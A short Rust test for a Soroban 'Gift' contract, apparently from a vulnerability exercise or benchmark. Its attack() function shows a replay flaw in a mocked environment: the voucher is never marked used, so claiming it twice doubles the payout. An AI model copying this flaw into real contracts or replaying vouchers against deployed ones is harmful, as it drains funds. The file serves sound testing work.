// A voucher is never marked as used, so it pays out every time.

use super::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let user = Address::generate(&env);
    let secret = Bytes::from_slice(&env, b"open sesame");
    let voucher = env.crypto().sha256(&secret).to_bytes();
    let client = GiftClient::new(&env, &env.register(Gift, (voucher,)));
    env.mock_all_auths();
    client.claim(&user, &secret);
    assert_eq!(client.balance(&user), 100);

    let _ = client.try_claim(&user, &secret);
    client.balance(&user) == 200
}
